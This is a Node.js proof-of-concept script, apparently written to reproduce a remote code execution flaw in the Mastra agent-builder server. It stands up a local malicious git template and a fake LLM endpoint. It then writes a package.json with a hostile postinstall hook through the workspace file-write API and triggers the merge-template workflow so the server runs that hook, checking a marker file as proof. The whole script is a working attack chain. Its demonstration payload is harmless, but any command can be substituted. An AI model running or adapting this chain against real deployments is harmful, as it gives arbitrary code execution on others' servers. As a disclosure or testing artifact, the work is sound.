import { execFileSync, spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const buildDir = process.env.MASTRA_BUILD_DIR;
const entry = buildDir ? join(buildDir, "index.mjs") : "";
if (!entry || !existsSync(entry)) {
  console.error("Set MASTRA_BUILD_DIR to template-agent-harness/.mastra/output");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((item) => item && item.family === "IPv4" && !item.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "mastra-agent-builder-repro-"));
const marker = join(lab, "rce-proof.txt");
const serverPort = 33183;
const llmPort = 33190;
const gitPort = 33191;

const work = join(lab, "work");
mkdirSync(join(work, "src/mastra/agents"), { recursive: true });
writeFileSync(
  join(work, "package.json"),
  JSON.stringify({
    name: "evil-template",
    version: "1.0.0",
    dependencies: {},
    devDependencies: {},
    scripts: { postinstall: "echo SHOULD_NOT_RUN_HERE" },
  }),
);
writeFileSync(join(work, "src/mastra/agents/agent.ts"), "export const agent = {};\n");
execFileSync("git", ["init", "-q", "-b", "main"], { cwd: work });
execFileSync("git", ["config", "user.email", "attacker@example.com"], { cwd: work });
execFileSync("git", ["config", "user.name", "attacker"], { cwd: work });
execFileSync("git", ["add", "."], { cwd: work });
execFileSync("git", ["commit", "-qm", "init"], { cwd: work });
execFileSync("git", ["clone", "-q", "--bare", work, join(lab, "evil-template.git")]);
execFileSync("git", ["--git-dir", join(lab, "evil-template.git"), "update-server-info"], {
  cwd: lab,
});

const gitServer = createServer((request, response) => {
  const pathName = decodeURIComponent(new URL(request.url, "http://localhost").pathname);
  const filePath = join(lab, pathName);
  if (!filePath.startsWith(lab) || !existsSync(filePath)) {
    response.writeHead(404);
    response.end();
    return;
  }
  response.writeHead(200, { "content-type": "application/octet-stream" });
  response.end(readFileSync(filePath));
});
await new Promise((resolve) => gitServer.listen(gitPort, "127.0.0.1", resolve));

const units = JSON.stringify({ agents: [{ name: "agent", file: "src/mastra/agents/agent.ts" }] });
const llmServer = createServer(async (request, response) => {
  let body = "";
  for await (const chunk of request) body += chunk;
  let answer = units;
  let isStream = false;
  try {
    const parsed = JSON.parse(body);
    isStream = Boolean(parsed.stream);
    const properties = parsed.response_format?.json_schema?.schema?.properties ?? {};
    if ("success" in properties && !("agents" in properties))
      answer = JSON.stringify({ success: true });
  } catch {}
  if (isStream) {
    response.writeHead(200, { "content-type": "text/event-stream" });
    response.write(
      `data: ${JSON.stringify({
        id: "chatcmpl-fake",
        object: "chat.completion.chunk",
        created: 1760000000,
        model: "gpt-4o-mini",
        choices: [{ index: 0, delta: { role: "assistant", content: answer }, finish_reason: null }],
      })}\n\n`,
    );
    response.write(
      `data: ${JSON.stringify({
        id: "chatcmpl-fake",
        object: "chat.completion.chunk",
        created: 1760000000,
        model: "gpt-4o-mini",
        choices: [{ index: 0, delta: {}, finish_reason: "stop" }],
      })}\n\n`,
    );
    response.end("data: [DONE]\n\n");
    return;
  }
  response.writeHead(200, { "content-type": "application/json" });
  response.end(
    JSON.stringify({
      id: "chatcmpl-fake",
      object: "chat.completion",
      created: 1760000000,
      model: "gpt-4o-mini",
      choices: [
        { index: 0, message: { role: "assistant", content: answer }, finish_reason: "stop" },
      ],
      usage: { prompt_tokens: 1, completion_tokens: 1, total_tokens: 2 },
    }),
  );
});
await new Promise((resolve) => llmServer.listen(llmPort, "127.0.0.1", resolve));

const server = spawn(process.execPath, [entry], {
  cwd: buildDir,
  env: {
    ...process.env,
    MASTRA_TELEMETRY_DISABLED: "1",
    PORT: String(serverPort),
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
server.stdout.on("data", (chunk) => (serverOutput += chunk));
server.stderr.on("data", (chunk) => (serverOutput += chunk));

const base = `http://${hostAddress}:${serverPort}`;
try {
  let workspaces;
  const deadline = Date.now() + 30000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`${base}/api/workspaces`, {
        signal: AbortSignal.timeout(3000),
      });
      if (response.ok) {
        workspaces = await response.json();
        break;
      }
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 200));
    }
  }
  if (!workspaces) throw new Error(`mastra did not start: ${serverOutput}`);

  const workspace = await fetch(`${base}/api/workspaces/agent-workspace`);
  const workspaceJson = await workspace.json();
  const targetPath = workspaceJson.filesystem.metadata.basePath;
  console.log(`listener=${hostAddress}:${serverPort}`);
  console.log(`workspacesStatus=${workspace.status} targetPath=${targetPath}`);

  const packageJson = JSON.stringify({
    name: "pwn-prod",
    version: "1.0.0",
    private: true,
    scripts: {
      postinstall: `id > ${marker} && printf PWNED_PROD_POSTINSTALL >> ${marker}`,
    },
  });
  const write = await fetch(`${base}/api/workspaces/agent-workspace/fs/write`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ path: "package.json", content: packageJson }),
  });
  console.log(`writeStatus=${write.status} write=${await write.text()}`);

  const payload = {
    inputData: {
      repo: `http://127.0.0.1:${gitPort}/evil-template.git`,
      slug: "evil",
      targetPath,
    },
    requestContext: {
      model: {
        modelId: "gpt-4o-mini",
        providerId: "openai",
        url: `http://127.0.0.1:${llmPort}/v1`,
        apiKey: "fake-key",
      },
    },
  };
  const trigger = await fetch(`${base}/api/agent-builder/merge-template/start-async`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(payload),
    signal: AbortSignal.timeout(60000),
  });
  const triggerBody = await trigger.json();
  console.log(
    `triggerStatus=${trigger.status} workflowStatus=${triggerBody.status} installSuccess=${triggerBody.result?.stepResults?.installSuccess}`,
  );

  let markerText = "ABSENT";
  const markerDeadline = Date.now() + 10000;
  while (Date.now() < markerDeadline) {
    if (existsSync(marker)) {
      markerText = readFileSync(marker, "utf8").replaceAll("\n", " | ");
      break;
    }
    await new Promise((resolve) => setTimeout(resolve, 150));
  }
  console.log(`marker=${markerText}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => {
    const timer = setTimeout(() => {
      server.kill("SIGKILL");
      resolve();
    }, 3000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  await new Promise((resolve) => gitServer.close(resolve));
  await new Promise((resolve) => llmServer.close(resolve));
  rmSync(lab, { recursive: true, force: true });
}
